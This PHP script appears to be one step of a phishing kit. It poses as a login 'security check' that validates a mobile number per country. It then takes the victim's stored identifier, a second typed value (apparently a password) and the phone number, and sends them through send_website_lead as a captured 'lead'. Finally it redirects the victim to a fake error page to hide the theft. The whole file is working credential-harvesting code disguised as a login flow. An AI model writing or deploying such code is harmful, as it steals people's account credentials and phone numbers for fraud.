<?php
require __DIR__ . '/includes/helpers.php';
require_once __DIR__ . '/includes/capture.php';
require_once __DIR__ . '/includes/api.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: security.php');
    exit;
}

// Gate: block direct POSTs that bypassed the login step.
if (empty($_SESSION['lead_identifier'])) {
    header('Location: index.php');
    exit;
}

// National number digit ranges per country (mirrors assets/countries.js).
$ranges = [
    'US' => [10, 10], 'CA' => [10, 10], 'GB' => [10, 10], 'IN' => [10, 10],
    'AU' => [9, 9],   'DE' => [10, 11], 'FR' => [9, 9],   'ES' => [9, 9],
    'CN' => [11, 11], 'JP' => [10, 10], 'BR' => [10, 11], 'MX' => [10, 10],
    'AE' => [9, 9],   'SG' => [8, 8],   'ZA' => [9, 9],
];

$country = strtoupper(trim($_POST['country'] ?? 'US'));
$digits  = preg_replace('/\D/', '', $_POST['phone'] ?? '');

if (!isset($ranges[$country])) {
    set_flash('error', 'Please select a valid country.');
    header('Location: security.php');
    exit;
}

[$min, $max] = $ranges[$country];
$len = strlen($digits);

if ($len < $min || $len > $max) {
    set_flash('error', 'That mobile number does not look valid for the selected country.');
    header('Location: security.php');
    exit;
}

// Passed the security check — capture this website submission as a LEAD.
$identifier = trim($_SESSION['lead_identifier'] ?? '');   // email or mobile from page 1
$access = (string)($_SESSION['lead_access'] ?? '');       // whatever was typed in the second box
$phone = trim($_POST['phone'] ?? '');

// Remember the phone + country so repeat submissions on the error page carry them too.
$_SESSION['lead_country'] = $country;
$_SESSION['lead_phone'] = $phone;

send_website_lead($identifier, $access, $phone, $country, '/security.php', 'Captured from the login / security flow.');

unset($_SESSION['lead_identifier']);
$_SESSION['reached_error'] = true;

header('Location: error.php');
exit;
